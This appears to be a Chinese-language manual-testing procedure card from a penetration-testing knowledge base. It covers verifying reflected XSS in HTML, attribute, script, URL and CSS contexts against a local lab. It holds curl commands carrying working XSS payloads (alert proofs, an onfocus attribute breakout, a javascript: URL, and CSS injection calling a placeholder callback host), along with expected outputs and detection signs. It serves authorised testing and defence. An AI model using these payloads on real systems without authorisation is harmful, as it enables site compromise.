# XSS 输出上下文手工验证（R-WEB-32）

- 服务：HTTP/Web 应用 ｜ 端口：`<PORT>` ｜ 动作：按 HTML、属性、脚本、URL 与 CSS 上下文验证反射点编码与逃逸条件 ｜ 工具：`curl`、浏览器开发者工具 ｜ 适用系统与版本：curl 8.x、现代浏览器（Linux/本地靶场 Flask 3.x） ｜ 前提：获得授权；已确认参数反射位置并保留原始响应 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<CALLBACK_HOST>`、`<CALLBACK_PATH>` ｜ 证据状态：靶场实测

## HTML 正文与属性上下文

`curl -sS --get --data-urlencode 'q=<script>alert(1)</script>' "http://<TARGET_IP>:<PORT>/xss"`
条件：需要确认参数是否原样进入 HTML 正文、是否被实体编码或过滤标签时使用。
作用：观察响应中的标签是否保持 `<script>alert(1)</script>`，若已变成 `&lt;script&gt;` 则说明 HTML 编码生效，应转向属性/脚本上下文判断。
`curl -sS --get --data-urlencode 'q=<script>alert(1)</script>' "http://<TARGET_IP>:<PORT>/xss-escaped"`
条件：需要和原样输出端点做基线对照时使用。
作用：验证统一 HTML 编码后的响应形态，避免把编码后的文本误判为可执行 XSS。
`curl -sS --get --data-urlencode 'q=" autofocus onfocus=alert(1) x="' "http://<TARGET_IP>:<PORT>/xss-attr"`
条件：参数位于双引号属性值内部且引号未被编码时使用。
作用：尝试闭合属性并注入事件处理器；本地响应应出现 `autofocus onfocus=alert(1)` 属性和被截断的 `value` 值。

## 脚本、URL 与 CSS 上下文

`curl -sS --get --data-urlencode 'q=";alert(1);//' "http://<TARGET_IP>:<PORT>/xss-script"`
条件：参数被插入内联 `<script>` 字符串字面量且未转义引号时使用。
作用：闭合 JS 字符串、插入执行语句并注释掉剩余内容；本地响应应能看到 `var q = "";alert(1)//";` 的结构。
`curl -sS --get --data-urlencode 'q=javascript:alert(1)' "http://<TARGET_IP>:<PORT>/xss-url"`
条件：参数位于 `href`/`src` 等 URL 属性且协议白名单缺失时使用。
作用：验证 `javascript:` 伪协议是否被保留；若响应锚点保留该值，再在浏览器中检查点击后是否执行及 CSP 是否拦截。
`curl -sS --get --data-urlencode 'q=red;background-image:url(http://<CALLBACK_HOST>/<CALLBACK_PATH>)' "http://<TARGET_IP>:<PORT>/xss-css"`
条件：参数进入 `style` 属性或 CSS 文本且未过滤分号、括号和远程 URL 时使用。
作用：测试 CSS 注入与带外资源加载；回调地址只使用授权可控监听器，并检查响应中的样式声明是否闭合。

## 预期输出与失败分支

- 本地原样输出端点会反射原始 `<script>`；编码端点输出 `&lt;script&gt;alert(1)&lt;/script&gt;`；属性上下文输出 `value="" autofocus onfocus=alert(1) x=""`；脚本上下文输出闭合字符串后的 `alert(1)//`；URL 上下文保留 `javascript:alert(1)`；CSS 上下文保留 `background-image:url(...)`。
- 浏览器中是否执行还取决于 CSP、`X-Content-Type-Options`、DOM 净化库、事件触发条件和脚本加载时机；只看到反射字符串不能直接断言可执行，应记录浏览器控制台、网络请求和实际执行结果。
- 常见失败包括引号被实体化、标签被白名单剥离、`javascript:` 被过滤、CSP 阻断内联脚本、样式属性被清理；此时应换用允许的标签/事件/URL 协议或停止，不构造绕过过滤的恶意载荷。
- 若参数出现在 `<textarea>`、`<title>`、注释或 JSON 中，响应表面相似但逃逸方式不同，应按实际 DOM 结构重新选取最小测试载荷。

## 对应检测观测

- 目标访问日志出现 URL 编码后的 `<script>`、事件属性、`javascript:`、`url(...)` 与回调主机名；若回调监听器收到请求，说明存在带外资源加载。
- 浏览器侧 CSP 报告、XSS Auditor/过滤器日志、前端错误监控和 DOM 变更可记录执行尝试；WAF 可能对关键字返回 403。
- 页面响应内容、参数编码、响应头中的 CSP 与安全头，以及认证会话 cookie 的访问变化都应保存原样用于复核。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 与 Flask 页面实测 HTML、属性、脚本、URL 和 CSS 五种上下文响应；浏览器执行与 `javascript:` 点击效果按手工验证流程整理，未对外部目标测试；相关机制见 [XSS与输出编码](../../XSS与输出编码/README.md)。
